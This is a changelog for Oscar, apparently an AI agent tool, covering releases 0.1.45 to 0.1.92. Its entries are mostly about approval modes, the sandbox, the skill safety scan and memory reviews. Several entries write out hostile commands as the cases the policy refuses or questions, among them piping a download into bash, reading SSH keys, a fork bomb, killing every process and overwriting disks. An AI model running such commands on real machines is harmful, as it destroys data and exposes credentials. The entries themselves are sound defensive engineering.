# Changelog

What changed in each Oscar release. The format follows
[Keep a Changelog](https://keepachangelog.com/en/1.1.0/), and versions follow
[Semantic Versioning](https://semver.org/) (before 1.0, a minor release may
change things in ways that need you to act; its entry says how).

## [Unreleased]

## [0.1.92] - 2027-01-02

### Added
- `oscar import --skill <name>` brings one skill of your previous agent that
  the safety scan left out, once you have read it. The import now also says
  which of your other skills refer to a skill that was left out.

### Fixed
- The safety scan no longer refuses a skill because it logs in over SSH with
  a key (`ssh -i ~/.ssh/deploy …`) or names the `known_hosts` file to use. It
  shows a warning instead. A skill that reads or copies a private key is
  still refused.
- `auto` mode no longer asks about a script written into the command when a
  pipe stands in front of it (`cat data | python3 - <<'EOF'`): what runs is
  that script, and it is still checked.
- A shell that reads a download through a numbered input
  (`curl … | bash 3<&0`) and an SSH key read by its name without the folder
  (`cat ${key##*/}`) now ask first.

## [0.1.91] - 2027-01-01

### Changed
- Oscar is now told to delete only what you named, or what it named to you
  before you agreed. When it finds more that could go too, such as older
  backups or other copies, it should leave that, tell you where it is and
  ask.

### Fixed
- `auto` mode no longer asks when a process search looks for several names
  at once (`pgrep -af 'node|bun'`), and the same for `ps` and `egrep`. The
  `|` in the quotes was taken for a pipe.

## [0.1.90] - 2026-12-31

### Changed
- Oscar can set its fallback models itself when you ask it to
  (`oscar config set fallback …`), like its main model.

### Fixed
- Oscar no longer asks you to approve a command with a change to its own
  settings that it then refuses to make. It says at once that you make that
  change yourself, and where. The rest of the command can be run without it.
- A command Oscar runs can no longer put a variable (`${NAME}`) into its
  settings, where the value of a saved key could be shown. Those you wrote
  yourself keep working.

## [0.1.89] - 2026-12-31

### Changed
- Commands that send mail or delete mail for good now ask you first, also in
  `auto` mode, for the usual mail programs (`himalaya`, `mail`, `mutt`,
  `sendmail`, `doveadm` and others). You can allow it once or for the
  session, or write an allow rule for it. Reading, drafting and moving mail
  is as before, and so are scheduled jobs that send mail.

### Fixed
- `auto` mode no longer asks when a command only checks whether a port is
  open (`bash -c "</dev/tcp/$host/$port"`).

## [0.1.88] - 2026-12-30

### Changed
- `oscar import grok-build` reads the setup of Grok Build, which was called
  Cursor. `oscar import cursor` still works.

### Fixed
- Oscar no longer asks for approval as if a command changed its own settings
  when a script kept in a variable is called with a word such as `setup`
  (`S="ssh host sh x.sh"; $S setup`). Where a command leaves open which
  program runs, the question now says that it may be Oscar.

## [0.1.87] - 2026-12-29

### Changed
- The chat opens with the new Oscar logo: the pixel letters of the website,
  lit from above, with the terminal's cursor. It takes the colours of your
  theme. A narrow terminal shows the name in plain letters, now also in the
  line chat.

### Fixed
- When a chat ends because its terminal closes or it is told to stop, a
  browser it opened now ends with it, and the browser's temporary profile is
  removed. With `browser_profile = "real"` that profile is a copy of your
  own, logins included. What an Oscar that was killed left behind goes at the
  next start.
- A command stopped at its time limit no longer prints `No such process`.
- A chat that is told to stop gives the terminal back in every terminal.

## [0.1.86] - 2026-12-28

### Changed
- With Claude Code as the model, a conversation stays loaded for an hour
  after the last message instead of 15 minutes. After a pause the next answer
  comes sooner, and long tool results stay known in full. While the machine
  is short of memory, it is still 15 minutes.
- A skill or memory review that fails is in the log, with the reason.

### Fixed
- With Claude Code as the model, a command that ran longer than 15 minutes
  (two minutes for a helper agent) made the task go on from a shortened copy
  of the conversation. The conversation now stays loaded while its tools run,
  for up to an hour.
- After `/undo`, an answer from another provider and a switch back to Claude
  Code, Claude could go on from the answer that was taken back. It now gets
  the conversation as it is.

## [0.1.85] - 2026-12-28

### Added
- A skill of yours that got too long is offered shorter: parts needed only
  sometimes move to files of the skill, word for word, with a line that says
  when to read each. It waits for your yes, and `oscar skills rollback`
  brings the skill back as it was.
- Oscar names the related skills when it reads one.

### Changed
- Notes on built-in skills and the files of a skill are kept like the skill
  itself: a lesson goes into the section it belongs to and takes the place
  of what it corrects.
- A skill, each of its reference files and the notes on a built-in skill
  hold 12,000 characters each when Oscar writes them. A longer one can still
  be changed, but does not grow.
- Oscar reads every skill a task touches before it acts, not only the
  closest one.
- The skill review reads a skill or a file before it changes it, also when
  the conversation did not use it.

### Fixed
- A lesson was lost when the review model's answer had a slip in its format
  or was cut off. The model is now asked once more.
- Accepting an update to a skill kept only the common fields of its
  frontmatter. It now stays as it was written.
- When a file of a skill could not be written, accepting an update could
  leave the skill changed by half.
- A file of a skill that is not UTF-8 text was replaced by what was added to
  it. It is now left as it is.

## [0.1.84] - 2026-12-27

### Changed
- Lessons improve a skill instead of piling up at its end. The skill review
  now reads the whole skill, puts a lesson into the section it belongs to,
  takes out what it corrects, and joins sections that say the same. A skill
  over 12,000 characters no longer grows: details go to a file of the skill.
- An update that rewords or removes text of a skill always waits for your
  yes, and shows each changed section with the lines that go and come.
- Updates to one skill can be accepted in any order. One is refused only
  when the same lines changed since.
- When Oscar opens a long skill, it sees which sections come after the part
  it was given, and where they start.
- On Matrix, Oscar waits for the homeserver to report something new instead
  of asking about three times a second.

### Fixed
- The skill review saw only the beginning of a long skill, so it could
  propose what the skill already said further down.
- A lesson no longer brings a second heading of the same name into a skill.
- When the skill review wrote to a file a skill already had, the file's
  earlier text was replaced. It now stays, and the new text follows it.

## [0.1.83] - 2026-12-25

### Added
- The full-screen chat can propose your next message: after a reply that
  leaves an obvious next step, the empty prompt shows it ("run the tests"),
  → or Tab fills it in and Enter sends it. When nothing is obvious, it shows
  none. Off by default, as each reply then makes one more small model call;
  `oscar config set suggest_next_message on` switches it on.

### Changed
- `/rollback` also takes back what a shell command changed, created or
  deleted, for the files the command names, a script it passes along
  included. Before, only changes made with Oscar's file tools could be
  undone.
- A rollback puts back a file whose folder is gone too, and a deleted file
  with its permissions.

### Fixed
- A reply that used up its output limit on thinking ended the turn with no
  answer. The model is now asked once more to answer or go on. This mostly
  concerned local models, whose limit is low.

## [0.1.82] - 2026-12-25

### Fixed
- A question you send while Oscar works, as a plain message or with
  `steer`, is answered while the work goes on. Models often read it and
  carried on without a reply. Oscar now asks them to answer first and
  reminds them when they do not, with every provider.
- With Claude Opus 5.5, Sonnet 5.5, Fable 5 and later, such an answer could
  arrive among the model's reasoning, which chats do not show. It is now
  shown as a message.
- The answer also reaches a chat whose activity display is off.

## [0.1.81] - 2026-12-24

### Changed
- In the chats, what you allow for the session stays allowed after a
  restart of the gateway, until the conversation ends.
- A question answered after its time has "Allow for this session" as well.

### Fixed
- 🔁 on a question whose time had run out did nothing in Matrix, and did
  not say so.

## [0.1.80] - 2026-12-24

### Changed
- `oscar doctor` says that most questions in a chat can still be answered
  after the waiting time.

### Fixed
- A command that works in a folder made on the way (`cd "$(mktemp -d)"`)
  and also uses an SSH key (`ssh -i`) is no longer refused as writing to
  the folder of that key.
- A write to `~/.ssh` is also refused after `cd ${key%/*}`, the folder a
  key lies in.

## [0.1.79] - 2026-12-22

### Changed
- In the chats, an approval question nobody answers in time stays open for
  24 hours. Oscar still goes on without running the command, and posts the
  question again with "Run it" and "Leave it". A later yes runs exactly
  that call, once. Questions Oscar asks every time, such as a payment card,
  still count as denied when the time is up.

## [0.1.78] - 2026-12-21

### Added
- Ctrl+D in the full-screen chat's `/sessions` / `/resume` picker deletes
  the highlighted session after a Y/N question. The current session, pinned
  ones and ones something refers to (a chat's current conversation, a
  scheduled job, a kanban card) are refused with the reason. Contributed by
  vtshly.

### Changed
- Every skill proposal waits on its own again, instead of being added to
  one that already waits for the same skill. A yes takes exactly what the
  proposal showed, and a no refuses only that one. Accepting a lesson
  still never makes another fail. Proposals that 0.1.76 and 0.1.77 combined
  are separated automatically; decide those from a new list (`proposals`),
  as the buttons on their earlier notices no longer decide anything. Lists
  and notices say what an update adds.
- Of several drafts of one new skill you accept the one you want; they are
  no longer put together, and `accept all` takes the newest. A new skill
  whose name is already taken is refused, and never changes the skill that
  has the name.

### Fixed
- When a skill review proposes a change, the notice always says if the
  conversation read web pages, mail or other untrusted content.
- A skill review that was shown a proposal still waiting for your yes no
  longer writes its own change at once: it proposes it and says why.
- A lesson is no longer taken for one that already waits, or is already
  kept, when only the skill's own text or the start of a longer line
  matched it.
- The background memory review runs again when the memory provider is set
  not to save conversations itself, and the `memory` tool no longer points
  the model to provider tools that are not there.
- An exchange a memory provider could not save is noted in the log.

## [0.1.77] - 2026-12-21

### Changed
- With a memory provider in use (`memory_provider`), conversations no
  longer fill `MEMORY.md` and `USER.md`. The background memory review does
  not run, as the provider gets every exchange itself, and the `memory`
  tool tells the model to keep facts, lessons and details in the provider
  and to change the two files only when you ask. Without a provider,
  nothing changes.

## [0.1.76] - 2026-12-21

### Fixed
- A skill lesson is no longer lost when several wait for the same skill.
  Before, a second proposal for a skill was written against the skill as
  it was, so accepting one made the other fail ("changed since this
  proposal was written"). Now one proposal waits per skill: a later lesson
  for it is added to the one waiting, so one yes takes them all, and the
  notice says so. This holds for updates to your skills, notes on built-in
  skills and new skills of the same name. Proposals that already wait side
  by side are joined when you list them or accept `all`.
- Accepting an update whose skill changed since (another change accepted
  or written at once, your own edit) adds it at the end of the skill as
  it is now, instead of refusing it; what the skill already says is not
  added twice. Other kinds of change to a changed skill are still refused.
  A new skill whose name was taken meanwhile is added to that skill, and a
  supporting file the skill already has keeps its text.
- The skill review is shown what already waits for your yes on a skill,
  so it does not propose the same lesson twice.
- Accepting a trim of a built-in skill's notes after an update no longer
  fails when notes were accepted after the comparison: those stay, after
  what the trim keeps, and are compared with the new version later.
  `accept all` takes proposals in the order they were made.

## [0.1.75] - 2026-12-19

### Fixed
- On Matrix, a command (`!queue …`, `!stop`) or a bare "yes" or "no" sent
  as a reply works as one. Some clients put a copy of the message you
  reply to in front of your words; Oscar now leaves it out of them. Before,
  such a reply counted as a new message, which could redirect a running
  turn and refuse an approval that was waiting. The model also no longer
  gets the message you replied to twice. Where that message cannot be
  fetched, the copy is the reply's quote.

## [0.1.74] - 2026-12-18

### Changed
- The key files any program keeps in its hidden folder in your home folder
  are protected like other agents' keys: `~/.<program>/.env`, `auth.json`
  and `credentials/`, and `.env` and `auth.json` in its `profiles/<name>/`.
  Reading or writing one asks a person every time, deleting one is
  refused, and the file tools do not read them. A glob in such a folder
  counts where it can match such a file there, and the whole folder
  (`grep -r`, `tar`, `cp -r`, `rm -rf`) where it holds one. A cache or a
  tool's `~/.local` holds none and stays an ordinary folder.
- Mnemosyne keeps its memory in `~/.oscar/mnemosyne/data` and its local
  model in `~/.oscar/mnemosyne/models`, unless you name other folders
  (`data_dir`, `MNEMOSYNE_MODEL_CACHE_DIR`). If you used Mnemosyne with
  Oscar before, its memory is in Mnemosyne's own default folder: set
  `data_dir` in `~/.oscar/mnemosyne/config.json` (or `MNEMOSYNE_DATA_DIR`)
  to it, or move the data over.
- `oscar import` finds your previous agent's home folder by what is in it:
  the hidden folder in your home folder with a `config.yaml` and a
  `memories/` folder. Where there is none, or more than one, name it with
  `--from <folder>`.

## [0.1.73] - 2026-12-17

### Fixed
- Short requests Oscar makes beside a chat leave a thinking model room to
  think before it answers. These are the check of your notes on a bundled
  skill after an update, the reviewer of `approve = "smart"`, the `/goal`
  judge, chat titles and the facts `memory_provider = "local"` keeps.
  Before, the thinking could use up the reply's limit, and the request
  failed with an answer that could not be read.
- You are no longer asked to approve a call that would be refused anyway.
  A change to Oscar's own settings from a chat, such as `oscar config set
  approve ask`, is refused at once, with where to make it: your own
  terminal, or the Config page of `oscar dashboard`. Before, you were
  asked, and it was refused after you approved. The same holds for a
  command that names Oscar's own data, a file the file tools may not
  write, a skill that is locked or not yours, a chat `send_message` may
  not post to, saving a login where nobody can type it, and a file an MCP
  argument may not read. Calls nobody is asked about run as before.

## [0.1.72] - 2026-12-17

### Changed
- On a touch screen, Enter in the dashboard's chat starts a new line and
  the Send button sends, as phone keyboards have no Shift+Enter.

### Fixed
- A command that ran out of time while a process it started in the
  background still held its output could end the turn with an internal
  error.
- Memory no longer stays locked when Oscar is stopped in the middle of
  writing it. Before, every later memory change failed until the lock
  file was removed by hand.
- Several `oscar` processes starting at once after an update no longer
  leave a bundled skill marked as edited, which kept it from being
  updated. A bundled skill that is exactly what ships counts as
  unchanged again.
- Each line of the audit logs is written in one piece, so two writers at
  the same moment no longer break each other's lines.
- Every `mkfs.*`, `systemctl reboot`, `poweroff` and `halt`, a signal
  to every process (`kill -9 -1`) and the classic fork bomb
  (`:(){ :|:& };:`) are refused in every mode, as `mkfs` and `reboot`
  already were. A `dd` that writes to a disk named with a double slash is
  refused too. `dd` to `/dev/null` or to its own output is no longer
  refused.
- In a chat, a command refused before it ran, such as one that names
  Oscar's own folder, reads "refused" instead of "failed".
- A folder whose name only starts like Oscar's own, such as
  `~/.oscar-old`, is no longer refused as Oscar's folder.
- Oscar can change a skill someone else wrote, and the skill keeps its
  author. Skills Oscar writes itself are still signed `Oscar`.
- The `himalaya` skill's guide to writing messages uses version 2's
  commands, as the skill itself does, and no longer suggests
  `message export`, which version 2 does not have.
- The web dashboard on a phone:
  - the chat box stays above the browser's bottom bar;
  - text fields no longer make an iPhone zoom in;
  - wide tables scroll sideways instead of squeezing their columns;
  - buttons and checkboxes are big enough to tap;
  - the top bar no longer fills a third of the screen.
- In the dashboard:
  - a message after an action shows where you are on the page;
  - every tab fits at 1024 pixels wide and more;
  - a sign-in link opened in a tab already on the sign-in page signs in;
  - Archive and Pin update the page at once;
  - a chat message that could not be sent goes back in the box, also
    when the sign-in had expired;
  - Enter in one of several questions moves on to the next one instead
    of sending the answers with the others left empty.
- In browsers that let only installed apps show notifications, such as
  Chrome on Android, turning on the dashboard's notifications no longer
  stops the Inbox count; the page says notifications are not available
  there.

## [0.1.71] - 2026-12-16

### Fixed
- When a command exits with 1 and its last step is not a test, a search
  or a comparison, as in `[ -n "$out" ] && echo "$out"`, it shows as
  failed: another step of it may have set that status.

## [0.1.70] - 2026-12-16

### Changed
- The `himalaya` skill covers more of version 2: options go before the
  words of a search, `message read` leaves a message unread and has no
  `--preview`, and `message read --raw` gives the original message with
  all its headers.

### Fixed
- A command that ends with echoes behind a test and exits with 1 because
  the test was false no longer shows as failed. An example is
  `[ -n "$out" ] && echo "$out"` in the last round of a loop that found
  nothing to print.
- A memory change waiting for approval says in words what it does
  ("add to MEMORY.md: …", "remove from MEMORY.md: …") and writes out the
  entry that a removal or replacement takes away. Before, its lines began
  with `+` or `-`, which a chat such as Matrix shows as list bullets, so
  an added entry and a removed one looked alike, and a removal named only
  an entry number. The memory notice and the `/refine` report say "added
  to" and "removed from" too.
- A waiting memory change removes or replaces the entry it showed, or
  fails, even when memory changed before it was approved. Before, an entry
  named by its number or by a piece of its text could by then be another
  one.
- When a memory file is full, Oscar and the background memory review are
  told to make room by removing entries that are out of date or repeated,
  merging related ones or shortening wording, and to keep names, paths,
  ids and numbers exactly as written. Before, a review could trim a file
  name or drop a fact to fit. When the review finds no room for something,
  the chat says that memory is full and how to make room.

## [0.1.69] - 2026-12-16

### Changed
- A redirect into a system folder gets the same answer as `tee` to the
  same file. Into `/etc` (`echo … > /etc/hosts`) it asks a person, and
  allowing it for the session covers later redirects into `/etc`; before,
  it was refused. Elsewhere in `/var`, `/usr`, `/dev` and the other system
  folders it is an ordinary write outside the project. Writing to a disk
  or the machine's memory stays refused, now also with `tee` and `cp`, and
  so does a write to `/proc/sysrq-trigger`. See
  [Approvals and sandbox](docs/approvals-and-sandbox.md).

### Fixed
- A sed script, a grep or rg pattern and an awk program are no longer
  taken for file names when a command is checked for reading keys: an
  edit such as `sed -i 's/=.*/=1/' app.conf` no longer asks as if it read
  an SSH key. The files such a command reads, those a sed script names
  included, are checked as before.
- An approval prompt the chat platform cannot take for a moment (it times
  out or answers with a server error) is posted again until the time to
  answer it is up. Before, it was refused at once. On Matrix it goes again
  as the same message, so it never shows twice. A new message in
  `interrupt` mode refuses such a prompt, as it does one that waits for an
  answer.
- An HTML error page from a proxy in front of a chat platform is shown by
  its title, on one line, in errors and logs. On Telegram such a page
  counts as a server error, so the message is sent again later.
- `search_files` accepts `output: "content"` and `"files_with_matches"`.
  Before, a call with either was rejected.

## [0.1.68] - 2026-12-15

### Added
- `oscar batch` can check the work. A prompt line may carry a `setup` and a
  `check` command, run in the prompt's workspace before and after the turn;
  the result says whether the check passed (`passed`, `check`), and
  `summary.json` counts passed, failed and unchecked prompts. See
  [Batch runs](docs/batch.md).

### Changed
- `yolo` is an approval mode of its own. With `--yolo`, `--approve yolo`,
  `approve = "yolo"` in `config.toml`, or `/yolo` (`!yolo` in chats),
  dangerous commands such as recursive deletes, hard resets and force
  pushes run without asking, each written to the audit log as
  `yolo_approved`. Before, `--yolo` and `/yolo` were other names for
  `auto`: use `--approve auto` or `/approvals auto` to keep being asked
  before dangerous commands. `auto` and the other modes are unchanged.
  What the policy refuses outright stays refused in every mode (removing
  the root or home folder, writing over a disk, Oscar's own keys and
  data). Changes to Oscar's own settings, a saved payment card, the tools
  of an untrusted MCP server and a command that cannot be read to the end
  still ask a person. Yolo is a person's choice only: it is not taken from
  the environment, and scheduled jobs use it only with
  `unattended_approve = "yolo"`. See
  [Approvals and sandbox](docs/approvals-and-sandbox.md).

### Fixed
- An editor connected over ACP is told when a turn stopped at its
  `max_turns` limit without a final answer: the stop reason is
  `max_turn_requests`. Before, it was `end_turn`.
- A command stopped at its time limit in a Docker container or over SSH
  returns what it printed until then, with a note on what to do for a
  command that takes longer, as on the host. Before, the output was lost.
- When a model reached through the Anthropic messages API declines to
  answer, the turn ends with a plain note saying so, where the answer would
  be or after the part that was written. Before, the request was sent again
  or the turn ended with an empty reply. A tool call in such a reply does
  not run.
- The cost shown for Claude models prices what a request wrote to the
  one-hour prompt cache at 2 × input. Before, every cache write was priced
  at the five-minute cache's 1.25 × input.
- The background skill review reads the tool calls that were made (for the
  shell, the command itself), with secrets redacted, alongside what was said
  and what came back. When a long skill is shown to it only in part, it is
  told where the text is cut.
- The bundled `simplify-code` skill runs its reviewers at the same time, in
  one `task` call.

## [0.1.67] - 2026-12-14

### Added
- `oscar insights` shows how turns ended, by model and Oscar version: the
  share that got an answer, the others by how they ended (`stopped`,
  `at_limit`, `provider_error`, `tool_error`, `loop_guard`, `stalled`), and
  how long a turn took. Oscar keeps this from this version on. `/insights`
  in the terminal chats shows it too, and `insights` in the chat gateways
  says it in one line.

### Fixed
- A long skill is read in full: `skill_view` returns up to 32,000
  characters at a time and says how to read on (`offset`). Before, a skill
  was cut at 20,000 characters and the rest could not be read.
- What a turn that ended in an error spent is counted in the usage and the
  cost. Before, only turns that got an answer were counted.

## [0.1.66] - 2026-12-14

### Fixed
- A message sent while Oscar waits on a background process
  (`process_manage` `wait`, up to ten minutes) is read at once, not after
  the wait, whether it redirects or steers the turn; the process keeps
  running. A steer now also ends a wait for a helper, as a redirect already
  did.
- `process_manage` `wait` says how long it really waited, not the timeout
  it was given.

## [0.1.65] - 2026-12-13

### Fixed
- A number, or `true` or `false`, that the model writes as text where a tool
  asks for one, such as `"timeout": "900"`, is taken as what the tool asks
  for, and the call runs, for MCP tools too. Before, the call did not run.
- A call that did not run says why, wherever Oscar shows its work:
  `× refused` only when policy or an approval turned it down, and
  `× invalid arguments` when the model wrote the call wrong.
- A `sed` or `perl` substitution with a `|` before a group, such as
  `sed -E "s/.*\| (a|b)/x/"`, is no longer taken for a file name and
  reported as reading credentials, also over `ssh` and in a script that runs
  the command line it is given.
- The docs give the right length for "allow for this session" on a dangerous
  call and on a tool of an untrusted MCP server: until the session ends,
  unless `dangerous_session_minutes` sets a limit.

## [0.1.64] - 2026-12-12

### Fixed
- A pasted or dropped image path sent on its own, such as a screenshot's,
  goes to the model as a picture instead of being read as an unknown
  command, in the full-screen and the line chat. A path with spaces is
  recognised whether it is quoted, escaped or as it is.
- A dangerous command handed to another program, such as a script that runs
  the command line it is given, is judged by its dangers alone. The prompt
  lists just those dangers, and "allow for this session" covers it when
  they are already allowed. A `cd`, a redirect or a `mkdir` in it no longer
  counts as a danger of its own.
- A regular expression with a group, such as `sed -E "s/.*(a|b)/x/"`, is no
  longer taken for a file name and reported as reading credentials, also
  inside `sh -c` and `docker exec`.

## [0.1.63] - 2026-12-12

### Added
- In the full-screen chat, when Oscar's reply ends in a question, the empty
  prompt suggests "yes": → or Tab fills it in, and Enter sends it. Type
  anything else to answer in your own words.

## [0.1.62] - 2026-12-12

### Changed
- "Allow for this session" works as upstream: it allows that danger, such
  as "recursive delete" or "reading credentials", for the rest of the
  conversation, wherever a command runs, including another folder, `sudo`
  and `ssh`. It no longer runs out after an hour (`dangerous_session_minutes`
  can still set a limit).

## [0.1.61] - 2026-12-12

### Fixed
- A command that ends in a `grep` finding nothing is no longer reported as
  failed when its pattern has a `|` or `;` in quotes, such as
  `grep -E 'a|b'`. A `|` or `;` in quotes or in a comment no longer ends a
  command when Oscar works out what an exit status means.

## [0.1.60] - 2026-12-11

### Changed
- The full-screen chat's status line shows a spinner while Oscar works, so
  it is clear at a glance that something is happening. It stands still while
  an approval or a question waits for you.

## [0.1.59] - 2026-12-11

### Added

- `oscar skills list --source <…>` lists only the skills from one place:
  `bundled`, `custom` (every skill not shipped with Oscar), `plugin`,
  `installed`, `user`, `agent`, `project` or `extra`, several with commas.
  `--off` lists only the skills turned off, everywhere or on a surface.
- In the terminal chats, `/skills` shows where each skill comes from and
  where it is turned off, in colour in the full-screen chat, and lists
  turned-off skills too. It takes the same filters (`/skills custom`,
  `/skills off`), turns skills off and on with `/skills disable` and
  `/skills enable` as `oscar skills disable | enable` do, and shows the
  categories with `/skills categories`.

### Fixed

- A helper could not be given a tool that waits behind tool search, such
  as `browser_vault`: the `task` tool refused its name. Such a tool can now
  be named in a helper's `tools` and is listed for the helper, so a helper
  can sign in with saved logins, with the same approval as Oscar's own.
- The browser did not start with a Chromium installed as a snap, such as
  Ubuntu's: its temporary profile was in the system's /tmp, which a snap
  cannot use, so Oscar never found the browser's DevTools port. A snap
  browser's temporary profile is now in the snap's own folder in your home
  directory (`~/snap/chromium/common`).

## [0.1.58] - 2026-12-10

### Added

- In the chat gateways, a message sent as a reply reaches the model with
  the message it answers quoted before it, so "what about this one?" has
  its "this". Telegram and Discord send that message along with the reply;
  on Matrix, where clients no longer include it, Oscar fetches it from the
  homeserver, decrypts it in encrypted rooms and takes its latest edit.

### Fixed

- Eight bundled skills (`pdf`, `microsoft-office`, `visual-design`,
  `infographic`, `architecture-diagram`, `p5js`, `dogfood` and
  `systematic-debugging`) said the model cannot see images, and the `pdf`
  skill said `read_file` and `web_fetch` cannot read PDFs. They now read a
  PDF's text with `read_file` and, when the model can see images, look at
  renders and screenshots through `vision_analyze` or the browser.

## [0.1.57] - 2026-12-09

### Changed

- On the ChatGPT plan (`openai-codex`), `codex_context = "extended"` uses
  the larger context window the plan also accepts for some models, up to
  900,000 tokens: for every model, or for one in its own
  `[models."openai-codex:<model>"]` table. `oscar doctor` and the model
  picker show both windows. Models whose names end in `-900k` in another
  agent's settings are imported without the ending, with this setting.

### Fixed

- On the ChatGPT plan, Oscar used the context window of OpenAI's API
  (1,050,000 tokens) instead of the plan's, which is 272,000 tokens for most
  models. It now reads each model's window from your account's model list
  and compresses before the plan's limit, instead of sending more than the
  plan gives, which some models refused.

## [0.1.56] - 2026-12-08

### Fixed

- A login saved in the vault is used from the next step on, also in a
  conversation that started before it was saved: `browser_vault` is offered
  wherever the browser is, even before anything is saved, and reads the
  vault at each call. It waits behind `tool_search` without moving other
  tools out of the list, and the `browser` tool now says to use it on
  sign-in, checkout and 2FA forms, and never to type a password, card
  number or code itself.
- Changing part of a memory entry no longer drops the rest of it. The
  `memory` tool's new `patch` changes exactly the text it names and keeps
  the rest of the entry; `replace`, which rewrote the whole entry from a
  piece of it, is refused and points to `patch`. A change waiting for
  approval that rewrites a whole entry says so.

## [0.1.55] - 2026-12-07

### Changed

- Oscar can set the models it works with itself: `oscar config set` of
  `aux_model`, `compression_model`, `title_model`, `review_model`,
  `vision_model` and `helper_model` runs from its own tools, as `model`
  already did. `approval_model`, the judge of smart approvals, is still
  yours to set.
- `bash` says what a known exit status means. `grep` finding nothing,
  `diff` finding a difference and a false `test` are no error, and the
  call no longer shows as failed; `find`, `curl`, `git` and signals name
  their cause.

### Fixed

- OpenCode Go and OpenCode Zen models that take images were taken for
  text-only, because their model lists name image types (`image/png`).
  Pictures now go to the model itself.
- Built-in models that providers have retired are no longer used. Session
  titles, background reviews and the smart-approval judge ran on a
  provider's built-in side model even after the provider dropped it (on
  OpenCode Go and OpenCode Zen, for example), so they failed. Oscar now
  reads the provider's model list once a day in the background and skips a
  built-in model it no longer has: the chat's model does the task, and an
  auto-detected provider starts on the first suggested model it still has.
- The built-in side models and suggested models are up to date for OpenCode
  Go and Zen, Fireworks, Novita, Nebius, Xiaomi and Upstage.
- OpenCode models whose family's usual API does not serve them failed,
  some after their first tool call (`subq-savant-1.4-free`,
  `minimax-m3.1-flash`). Oscar now uses the API OpenCode's model list names
  for the model, and reads the context window from that list too.
- Asking Oscar's command line for help from its own tools
  (`oscar setup --help`) shows the help; it was refused.
- A command you type yourself in a chat (`!oscar config set …`) was
  refused as if one of Oscar's tools ran it. It now runs as in a terminal.

## [0.1.54] - 2026-12-07

### Fixed

- "Allow for this session" on a command that reads a secret store now
  covers every read of one for the session: "reading credentials". It was
  kept as that exact command whenever the line named a second path (even
  `2>/dev/null`), so a similar command asked again.
  Writing one is "writing credentials" the same way.

## [0.1.53] - 2026-12-07

### Fixed

- "Allow for this session" for work on a server also covers that work
  with a time limit in front (`timeout 60 ssh …`) and a filter for what it
  prints behind (`| tail -20`); these asked again each time.
- `ansible HOSTS -m shell -a …` (or `command`, `raw`) is granted for those
  hosts like `ssh` for its server: "dangerous commands through ansible on
  web1". Other hosts, another login or inventory, and options that run
  something here (`-c local`, `-e`, `--ssh-common-args`) still ask.
- A text file written with `cat > notes.txt <<'EOF'` is no longer read as
  commands because a later command in the line has a pipe (`git log |
  head`): text that named a key file, or a line starting with a number,
  asked as "1. may run a dangerous command".
- A prompt names each danger once: three `rsync --delete` in one line say
  "rsync deletes files on another machine" once.

### Changed

- A program that writes system configuration asks, as upstream does:
  `tee /etc/hosts`, `cp app.conf /etc/nginx/…`, `install … /etc/…`, `mv`
  in or out of `/etc`, `sed -i … /etc/…`. These ran without asking in
  auto mode, while `> /etc/…` is refused. "Allow for this session" covers
  the later ones of the same program.

## [0.1.52] - 2026-12-07

### Fixed

- "Allow for this session" on dangerous work over `ssh` also covers the
  later lines that do more around that work on the same server: a script
  given as input (`ssh server 'bash -s' <<'EOF'`), a file sent there or
  edited here first (`scp`, a `python3` script), `cd`, comments, and a
  server named first (`H=203.0.113.7; ssh root@$H …`). These asked again
  each time. A line with a danger on this machine, a second server, or
  anything that changes how `ssh` is found or the line runs (`PATH=…`, a
  function, `if`, a loop, `$(…)`) still asks.

## [0.1.51] - 2026-12-06

### Fixed

- Compaction no longer runs again on every turn when the latest messages
  are large: the recent messages kept word for word take at most half of
  what triggers compaction (the newest two always stay), so a few large
  pastes or tool outputs are summarised instead of kept by count.
- Oscar's size estimates follow how the model counts tokens, learned from
  the prompt size the provider reports; a model that counts the same text as
  more tokens (Claude's count is about 1.6 times another's) is compacted in
  time, also right after a compaction.
- `oscar doctor` shows when compaction really starts: where the room kept
  for a reply moves it below the configured share (a 256k window with
  128k-token replies compacts at about half, not at 75%), it says so, with
  the tokens.
- The full-screen chat's status line says what its numbers are: `context
  25k · 3%` (the conversation's size now, and its share of the window), and
  what the session cost (`$0.01 spent`), or the tokens it used when no
  price is known (`670k tokens used`), instead of a token total that read
  like the context's size. That count grows with each model call of a
  running turn; it stayed at the earlier total until the turn ended.

## [0.1.50] - 2026-12-06

### Fixed

- Tool cards for calls such as a web search, a web fetch or an image
  question say what was asked (the query, the URL, the image) instead of
  the tool's name twice, in the chats, the dashboard and editors.
- In the terminal chats, one of Oscar's commands written as the chat
  gateways write them (`!steer hold on`) is no longer run as a shell command
  that fails: the chat says so, and the full-screen chat puts
  `/steer hold on` in the input. A name the shell knows (`!diff`) still
  runs.

## [0.1.49] - 2026-12-06

### Fixed

- The privacy check for skills counts your home path only as a path of its
  own: with your home at `/root`, a skill or skill update that names
  `/proc/<pid>/root` or `/mnt/root` is no longer refused.
- Replacing or removing a memory entry by its text also works when the text
  starts with the entry's number as the memory list shows it (`6.`).

## [0.1.48] - 2026-12-06

### Fixed
- "Allow for this session" on a command that does over `ssh` what Oscar
  refuses on this machine (writing under `/etc`, for example) covers later
  commands with the same danger, also on other servers and with other work
  around it. The prompt names that danger alone, without the ordinary steps
  around it.
- Writing to a command's own output by name (`> /dev/stderr`,
  `/dev/stdout`, `/dev/tty`) is treated like `>&2` instead of being refused
  as a write into `/dev`.
- A redirect to the shell's network paths (`> /dev/tcp/HOST/PORT`), as in
  a quick port check, is a network connection that follows the approval
  mode instead of being refused.
- A shell command stopped at its time limit returns what it printed until
  then, with a note on how to give it more time.
- A command ended by a signal reports the exit status a shell does (143
  for SIGTERM) instead of -1.
- The skill review no longer offers notes on a built-in skill, or a
  supporting file, that the skill scan refuses when accepted: the chat is
  told the lesson was not kept and why, instead of getting a proposal that
  fails when you accept it.

## [0.1.47] - 2026-12-04

### Changed
- Message drafts go in the workspace's `drafts` folder. Inside a git
  repository, Oscar adds that folder to the repository's local ignore list
  (`.git/info/exclude`), so git never offers its files for a commit; a
  `drafts` folder the repository already tracks is left alone.

## [0.1.46] - 2026-12-04

### Changed
- Commits stage files by name: when Oscar commits, it names each file that
  belongs to the change instead of staging everything (`git add -A`,
  `git add .`).

## [0.1.45] - 2026-12-04

### Added
- An inbox for the results of scheduled jobs. A job that delivers to
  `inbox` files each run with something to say there, unread, beside any
  chat it also delivers to (`deliver: "inbox,telegram"`); it is where jobs
  made in a terminal, with `oscar cron add`, from a blueprint in a terminal
  or in the dashboard report unless told otherwise (they used to be only
